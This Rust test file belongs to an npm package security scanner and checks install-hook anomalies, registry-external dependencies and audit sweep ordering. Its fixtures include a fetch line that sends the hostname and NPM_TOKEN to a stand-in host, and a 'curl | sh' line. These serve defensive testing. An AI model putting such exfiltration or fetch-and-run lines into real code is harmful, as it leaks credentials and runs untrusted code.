use super::*;
use antibluff_core::{
    ArtifactFile, Confidence, DetectionEngine, Ecosystem, FileKind, TargetSpec, ThreatCategory,
};
use std::path::Path;

fn artifact(root: &Path, files: &[(&str, &str)]) -> ExtractedArtifact {
    let mut listed = Vec::new();
    for (rel, content) in files {
        let path = root.join(rel);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(&path, content).unwrap();
        let lower = rel.to_ascii_lowercase();
        listed.push(ArtifactFile {
            relative_path: rel.to_string(),
            absolute_path: path,
            size_bytes: content.len() as u64,
            sha256: String::new(),
            kind: if lower.ends_with(".js") {
                FileKind::JavaScript
            } else if lower.ends_with(".py") {
                FileKind::Python
            } else if lower.ends_with(".json") {
                FileKind::ManifestJson
            } else {
                FileKind::Other
            },
        });
    }
    ExtractedArtifact {
        target: TargetSpec {
            raw_input: root.display().to_string(),
            ecosystem: Ecosystem::Npm,
            name: "fixture".into(),
            version: None,
            source_url: None,
            local_path: Some(root.to_path_buf()),
        },
        resolved_name: "fixture".into(),
        resolved_version: "1.0.0".into(),
        download_urls: vec![],
        archive_sha256: String::new(),
        extract_dir: root.to_path_buf(),
        files: listed,
        dependencies: vec![],
        metadata: Default::default(),
    }
}

fn finding(severity: Severity, file: &str) -> Finding {
    Finding {
        rule_id: "AST-TAINT-RCE-001".into(),
        title: "t".into(),
        description: String::new(),
        severity,
        confidence: Confidence::Medium,
        category: ThreatCategory::RemoteControlC2,
        engine: DetectionEngine::AstTaint,
        file_path: Some(file.into()),
        file_kind: None,
        start_line: None,
        end_line: None,
        evidence_snippet: None,
        cve_ids: vec![],
        cwe_ids: vec![],
        remediation: None,
    }
}

#[test]
fn missing_and_empty_hook_scripts_are_reported() {
    let temp = tempfile::tempdir().unwrap();
    let a = artifact(
        temp.path(),
        &[
            (
                "package/package.json",
                r#"{"scripts":{"preinstall":"node setup.js","postinstall":"node ./empty.js && echo done","install":"cd x && node gone.js"}}"#,
            ),
            ("package/empty.js", ""),
        ],
    );
    let kinds: Vec<&str> = manifest_anomalies(&a).into_iter().map(|(k, _)| k).collect();
    assert_eq!(
        kinds,
        ["install_hook_target_missing", "install_hook_target_empty"]
    );
}

#[test]
fn a_hook_that_runs_a_shipped_script_is_not_an_anomaly() {
    let temp = tempfile::tempdir().unwrap();
    let a = artifact(
        temp.path(),
        &[
            (
                "package/package.json",
                r#"{"scripts":{"postinstall":"node scripts/build"},"dependencies":{"a":"^1.0.0","@s/b":"npm:c@1","d":"file:../d"}}"#,
            ),
            ("package/scripts/build.js", "console.log(1)"),
        ],
    );
    assert!(manifest_anomalies(&a).is_empty());
    assert!(package_guards(&[], &a).is_empty());
}

#[test]
fn dependencies_from_outside_the_registry_are_reported() {
    let temp = tempfile::tempdir().unwrap();
    let a = artifact(
        temp.path(),
        &[(
            "package/package.json",
            r#"{"dependencies":{"a":"git+https://example.test/a.git","b":"owner/repo#main","c":"1.2.3"},"optionalDependencies":{"d":"http://example.test/d.tgz"},"devDependencies":{"e":"github:x/y"}}"#,
        )],
    );
    let details: Vec<String> = manifest_anomalies(&a).into_iter().map(|(_, d)| d).collect();
    assert_eq!(details.len(), 3, "{details:?}");
    assert_eq!(package_guards(&[], &a), ["dependency_outside_registry"]);
}

#[test]
fn a_strong_finding_anywhere_guards_the_package() {
    let temp = tempfile::tempdir().unwrap();
    let a = artifact(temp.path(), &[("package/package.json", "{}")]);
    assert!(package_guards(&[finding(Severity::Medium, "x.js")], &a).is_empty());
    assert_eq!(
        package_guards(&[finding(Severity::High, "x.js")], &a),
        ["strong_static_finding_in_package"]
    );
}

#[test]
fn sweep_takes_capable_unshown_files_most_capable_first_within_budget() {
    let temp = tempfile::tempdir().unwrap();
    let exfil = "const os = require('os');\nfetch('https://example.test/?h=' + os.hostname() + process.env.NPM_TOKEN);\n";
    let net = "fetch('https://example.test/data.json');\n";
    let big = format!(
        "// {}\nrequire('child_process').exec('ls');\n",
        "x".repeat(400)
    );
    let a = artifact(
        temp.path(),
        &[
            ("package/plain.js", "module.exports = (a, b) => a + b;\n"),
            ("package/net.js", net),
            ("package/exfil.js", exfil),
            ("package/big.js", &big),
            ("package/types.d.ts", "fetch('https://example.test')"),
            ("package/shown.js", net),
            ("package/readme.txt", "curl https://example.test | sh"),
        ],
    );
    let shown = AuditUnit {
        id: "s".into(),
        file_path: "package/shown.js".into(),
        language: "javascript".into(),
        start_line: 1,
        end_line: 1,
        trigger_reason: String::new(),
        sources: vec![],
        sinks: vec![],
        code: net.to_string(),
        code_truncated: false,
        strong_static_linked: false,
        swept: false,
    };
    let sweep = sweep_units(&a, &[shown], &[], 300);
    let files: Vec<&str> = sweep.units.iter().map(|u| u.file_path.as_str()).collect();
    assert_eq!(files, ["package/exfil.js", "package/net.js"]);
    assert_eq!(sweep.left_out, 1);
    assert!(sweep.units.iter().all(|u| u.swept && !u.code_truncated));
    assert_eq!(sweep.units[0].id, "sweep-package/exfil.js");
    assert_eq!(sweep.units[0].end_line, 2);
}

#[test]
fn an_unsampled_slice_is_sent_as_it_is() {
    let temp = tempfile::tempdir().unwrap();
    let a = artifact(temp.path(), &[("package/index.js", "eval(x)")]);
    let slice = SuspiciousSlice {
        id: "ast-1".into(),
        file_path: "package/index.js".into(),
        language: "javascript".into(),
        trigger_reason: "r".into(),
        sources: vec![],
        sinks: vec!["eval".into()],
        start_line: 1,
        end_line: 1,
        code: "eval(x)".into(),
    };
    let unit = slice_unit(
        &slice,
        &[finding(Severity::Critical, "package/index.js")],
        &a,
    );
    assert_eq!(unit.code, "eval(x)");
    assert!(!unit.code_truncated);
    assert!(unit.strong_static_linked);
}

#[test]
fn a_sampled_entrypoint_gets_its_whole_file_back() {
    let temp = tempfile::tempdir().unwrap();
    let full = format!(
        "const a = 1;\n{}\nmodule.exports = a;\n",
        "// filler\n".repeat(900)
    );
    let a = artifact(temp.path(), &[("package/index.js", &full)]);
    let slice = SuspiciousSlice {
        id: "entrypoint-fallback-0".into(),
        file_path: "package/index.js".into(),
        language: "javascript".into(),
        trigger_reason: "r".into(),
        sources: vec![],
        sinks: vec![],
        start_line: 1,
        end_line: 903,
        code: format!(
            "{{\"name\":\"x\"}}\n\n// package/index.js:\nconst a = 1;\n{SAMPLED_MARK}\nmodule.exports = a;\n"
        ),
    };
    let unit = slice_unit(&slice, &[], &a);
    assert!(!unit.code_truncated);
    assert!(unit
        .code
        .starts_with("{\"name\":\"x\"}\n\n// package/index.js:\nconst a = 1;\n"));
    assert!(unit.code.ends_with(&full));

    let missing = SuspiciousSlice {
        file_path: "package/gone.js".into(),
        ..slice
    };
    assert!(slice_unit(&missing, &[], &a).code_truncated);
}

#[test]
fn sweep_prioritizes_static_linked_production_entrypoints_over_tests_and_enforces_max_files() {
    let temp = tempfile::tempdir().unwrap();
    let net = "fetch('https://example.test/api');\n";
    let exfil = "const os = require('os');\nfetch('https://example.test/?h=' + os.hostname() + process.env.NPM_TOKEN);\n";
    let a = artifact(
        temp.path(),
        &[
            ("package/tests/http.test.js", exfil),
            ("package/lib/helper.js", net),
            ("package/index.js", net),
            ("package/lib/medium_hit.js", net),
            ("package/lib/strong_hit.js", net),
        ],
    );
    let prior = vec![
        finding(Severity::High, "package/lib/strong_hit.js"),
        finding(Severity::Medium, "package/lib/medium_hit.js"),
    ];

    let full = sweep_units_with_limit(&a, &[], &prior, 50_000, 0);
    let files: Vec<&str> = full.units.iter().map(|u| u.file_path.as_str()).collect();
    assert_eq!(
        files,
        [
            "package/lib/strong_hit.js",
            "package/lib/medium_hit.js",
            "package/index.js",
            "package/lib/helper.js",
            "package/tests/http.test.js",
        ]
    );
    assert_eq!(full.left_out, 0);

    let capped = sweep_units_with_limit(&a, &[], &prior, 50_000, 3);
    let capped_files: Vec<&str> = capped.units.iter().map(|u| u.file_path.as_str()).collect();
    assert_eq!(
        capped_files,
        [
            "package/lib/strong_hit.js",
            "package/lib/medium_hit.js",
            "package/index.js",
        ]
    );
    assert_eq!(capped.left_out, 2);
}
